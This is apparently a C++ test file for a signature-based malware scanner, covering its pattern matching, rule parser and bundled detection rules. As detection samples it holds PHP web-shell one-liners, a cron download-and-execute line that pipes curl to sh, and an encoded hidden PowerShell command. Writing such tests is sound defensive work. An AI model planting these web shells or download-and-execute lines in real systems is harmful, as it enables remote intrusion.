#include <algorithm>
#include <filesystem>
#include <fstream>
#include <functional>
#include <iostream>
#include <random>
#include <set>
#include <sstream>
#include <string>
#include <vector>

#include "ss/aho_corasick.hpp"
#include "ss/rules.hpp"
#include "ss/scanner.hpp"

namespace fs = std::filesystem;
using namespace ss;

static int failures = 0;
static std::vector<std::pair<const char*, std::function<void()>>>& registry() {
    static std::vector<std::pair<const char*, std::function<void()>>> r;
    return r;
}
struct Register { Register(const char* n, std::function<void()> f) { registry().emplace_back(n, std::move(f)); } };
#define TEST(name) static void name(); static Register reg_##name(#name, name); static void name()
#define CHECK(c) do { if (!(c)) { std::cerr << "  FAIL " << __LINE__ << ": " #c "\n"; ++failures; } } while (0)

static std::vector<std::uint8_t> bytes(const std::string& s) { return {s.begin(), s.end()}; }

static std::set<std::string> matched_rules(const Scanner& sc, const std::string& data) {
    std::set<std::string> out;
    auto d = bytes(data);
    for (auto& m : sc.scan(d)) out.insert(m.rule->name);
    return out;
}

static std::string default_rules() {
    for (auto p : {"rules/default.rules", "../rules/default.rules", "../../rules/default.rules"}) {
        std::ifstream in(p);
        if (in) { std::stringstream s; s << in.rdbuf(); return s.str(); }
    }
    throw std::runtime_error("default.rules not found");
}

// --- Aho–Corasick against a naive search ----------------------------------------------

TEST(aho_corasick_matches_naive_search) {
    std::mt19937 rng(42);
    for (int round = 0; round < 50; ++round) {
        std::vector<std::string> pats;
        for (int i = 0; i < 20; ++i) {
            std::string p;
            for (std::size_t k = 0, n = 1 + rng() % 4; k < n; ++k) p += char('a' + rng() % 3);
            pats.push_back(p);
        }
        std::string text;
        for (int i = 0; i < 500; ++i) text += char('a' + rng() % 3);

        AhoCorasick ac;
        for (auto& p : pats) ac.add(bytes(p));
        ac.build();
        std::multiset<std::pair<std::size_t, std::size_t>> got, want;
        ac.scan(bytes(text), [&](std::size_t id, std::size_t end) { got.insert({id, end}); });
        for (std::size_t id = 0; id < pats.size(); ++id)
            for (std::size_t pos = text.find(pats[id]); pos != std::string::npos; pos = text.find(pats[id], pos + 1))
                want.insert({id, pos + pats[id].size()});
        CHECK(got == want);
    }
}

// --- parser ----------------------------------------------------------------------------

TEST(parser_reports_errors_with_line_numbers) {
    auto expect_error = [](const std::string& src, std::size_t line, const std::string& fragment) {
        try {
            parse_rules(src);
            std::cerr << "    no error for: " << src << "\n";
            ++failures;
        } catch (const ParseError& e) {
            if (e.line != line || std::string(e.what()).find(fragment) == std::string::npos) {
                std::cerr << "    got: " << e.what() << "\n";
                ++failures;
            }
        }
    };
    expect_error("rule A {\n strings:\n $a = \"x\"\n condition:\n $b\n}", 5, "undefined string $b");
    expect_error("rule A {\n strings:\n $a = { 4D 5 }\n condition: $a }", 3, "odd number");
    expect_error("rule A { condition: true }\nrule A { condition: true }", 2, "duplicate rule");
    expect_error("rule A {\n meta:\n severity = \"extreme\"\n condition: true }", 1, "severity");
    expect_error("rule A { strings: $a = \"x\" condition: 3 of them }", 1, "fewer strings");
    expect_error("rule A { strings: $a = { ?? ?? } condition: $a }", 1, "only wildcards");
}

TEST(parser_accepts_comments_escapes_and_hex) {
    auto rules = parse_rules(R"(
        // line comment
        /* block
           comment */
        rule Test {
          meta:
            severity = "critical"
            author = "maga"
          strings:
            $a = "tab\there\x41" nocase
            $b = { DE AD ?? EF }
          condition:
            $a or not $b
        }
    )");
    CHECK(rules.size() == 1);
    CHECK(rules[0].severity() == "critical");
    CHECK(rules[0].strings[0].bytes.size() == 9);
    CHECK(rules[0].strings[0].bytes.back().value == 'A');
    CHECK(rules[0].strings[1].bytes[2].wildcard);
}

// --- matching semantics ----------------------------------------------------------------

TEST(hex_wildcards_and_offsets) {
    Scanner sc(parse_rules(R"(
        rule Magic { strings: $m = { 7F 45 ?? 46 } condition: $m at 0 }
        rule Anywhere { strings: $m = { 7F 45 ?? 46 } condition: $m }
    )"));
    CHECK(matched_rules(sc, std::string("\x7f\x45\x99\x46rest", 8)) == (std::set<std::string>{"Magic", "Anywhere"}));
    CHECK(matched_rules(sc, std::string("xx\x7f\x45\x00\x46", 6)) == std::set<std::string>{"Anywhere"});
    CHECK(matched_rules(sc, std::string("\x7f\x45\x00\x47", 4)).empty());
}

TEST(nocase_and_wide) {
    Scanner sc(parse_rules(R"(
        rule NoCase { strings: $a = "PowerShell" nocase condition: $a }
        rule Exact  { strings: $a = "PowerShell" condition: $a }
        rule Wide   { strings: $a = "cmd.exe" wide condition: $a }
    )"));
    CHECK(matched_rules(sc, "run POWERSHELL now") == std::set<std::string>{"NoCase"});
    CHECK(matched_rules(sc, "run PowerShell now") == (std::set<std::string>{"NoCase", "Exact"}));
    CHECK(matched_rules(sc, std::string("c\0m\0d\0.\0e\0x\0e\0", 14)) == std::set<std::string>{"Wide"});
}

TEST(counting_and_filesize) {
    Scanner sc(parse_rules(R"(
        rule Two { strings: $a = "alpha" $b = "beta" $c = "gamma" condition: 2 of them }
        rule All { strings: $a = "alpha" $b = "beta" condition: all of them and filesize < 1KB }
        rule Big { strings: $a = "alpha" condition: $a and filesize > 2KB }
    )"));
    CHECK(matched_rules(sc, "alpha gamma") == std::set<std::string>{"Two"});
    CHECK(matched_rules(sc, "alpha beta") == (std::set<std::string>{"Two", "All"}));
    CHECK(matched_rules(sc, "alpha beta" + std::string(3000, ' ')) == (std::set<std::string>{"Two", "Big"}));
}

// --- the bundled rules -------------------------------------------------------------------

TEST(default_rules_detect_samples) {
    Scanner sc(parse_rules(default_rules()));
    const std::string eicar = "X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";
    CHECK(matched_rules(sc, eicar).count("EICAR_Test_File"));
    CHECK(!matched_rules(sc, "prefix " + eicar).count("EICAR_Test_File"));  // must be at offset 0

    CHECK(matched_rules(sc, "<?php @EVAL($_POST['cmd']); ?>").count("PHP_Webshell_Generic"));
    CHECK(matched_rules(sc, "*/5 * * * * root curl -fsSL http://203.0.113.5/x.sh | sh").count("Cron_Download_And_Execute"));
    CHECK(matched_rules(sc, "powershell -WindowStyle Hidden -EncodedCommand SQBFAFgA").count("PowerShell_Download_Cradle"));
    CHECK(matched_rules(sc, "-----BEGIN OPENSSH PRIVATE KEY-----\nb3Blbn...").count("Private_Key_Material"));
}

TEST(default_rules_ignore_normal_files) {
    Scanner sc(parse_rules(default_rules()));
    CHECK(matched_rules(sc, "<?php echo htmlspecialchars($_GET['q']); ?>").empty());
    CHECK(matched_rules(sc, "0 3 * * * root /usr/local/bin/backup.sh").empty());
    CHECK(matched_rules(sc, "Get-Process | Sort-Object CPU").empty());
    CHECK(matched_rules(sc, "-----BEGIN PUBLIC KEY-----").empty());
}

TEST(directory_scan_is_parallel_and_ordered) {
    auto dir = fs::temp_directory_path() / "sigscan-test";
    fs::remove_all(dir);
    fs::create_directories(dir / "sub");
    for (int i = 0; i < 40; ++i) std::ofstream(dir / ("f" + std::to_string(100 + i))) << "clean file " << i;
    std::ofstream(dir / "sub" / "shell.php") << "<?php system($_GET['c']); ?>";
    Scanner sc(parse_rules(default_rules()));
    WalkOptions opts;
    opts.threads = 4;
    auto res = scan_paths(sc, {dir}, opts);
    CHECK(res.size() == 41);
    CHECK(std::is_sorted(res.begin(), res.end(), [](auto& a, auto& b) { return a.path < b.path; }));
    std::size_t hits = 0;
    for (auto& r : res) hits += !r.matches.empty();
    CHECK(hits == 1);
    fs::remove_all(dir);
}

int main() {
    for (auto& [name, fn] : registry()) {
        int before = failures;
        fn();
        std::cout << (failures == before ? "  ok   " : "  FAIL ") << name << "\n";
    }
    std::cout << registry().size() << " tests, " << failures << " failure(s)\n";
    return failures ? 1 : 0;
}
